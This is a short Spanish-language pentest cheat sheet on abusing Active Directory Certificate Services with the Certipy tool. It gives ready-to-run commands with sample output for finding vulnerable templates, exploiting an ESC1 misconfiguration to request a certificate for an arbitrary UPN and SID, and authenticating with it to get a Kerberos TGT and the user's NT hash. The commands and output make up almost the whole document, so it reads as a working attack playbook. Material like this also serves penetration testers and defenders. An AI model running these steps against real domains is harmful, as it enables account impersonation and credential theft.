# certipy-Ad

{% embed url="https://github.com/ly4k/Certipy/wiki" %}

## **Enumerar AD CS** :&#x20;

El atacante se ejecuta `certipy find`para descubrir cualquier configuración vulnerable.

```sh
certipy-ad find -u '<user>@<domain>' -p '<pass>' -dc-ip '<ip>' -text -enabled -hide-admins
```

## **Solicitar un certificado** :&#x20;

Supongamos que el resultado de la búsqueda muestra **ESC1** en una plantilla que los usuarios del dominio pueden inscribir. El atacante puede intentar explotarlo:

```sh
certipy-ad req -u '<user>@<domain>' -p '<pass>' -dc-ip '<ip>' -target 'CA.CORP.LOCAL' -ca 'CORP-CA' -template '<UserTemplate>' -upn '<user>@<domain>' -sid '<sid>'

[*] Requesting certificate via RPC
[*] Request ID is 1
[*] Successfully requested certificate
[*] Got certificate with UPN '<user>@<domain>'
[*] Certificate object SID is '<sid>'
[*] Wrote certificate and private key to '<user>.pfx'
```

## **Autenticarse con el certificado:**

```sh
certipy-ad auth -pfx '<user>.pfx' -dc-ip '<ip>'

[*] Certificate identities:
    SAN UPN: '<user>@<domain>'
    Security Extension SID: '<sid>'
[*] Using principal: '<user>@<dmain>'
[*] Trying to get TGT...
[*] Got TGT
[*] Wrote credential cache to '<user>.ccache'
[*] Trying to retrieve NT hash for '<user>'
[*] Got hash for '<user>@<domain>':
    aad3b435b51404eeaad3b435b51404ee:fc525c9683e8fe067095ba2ddc971889
```
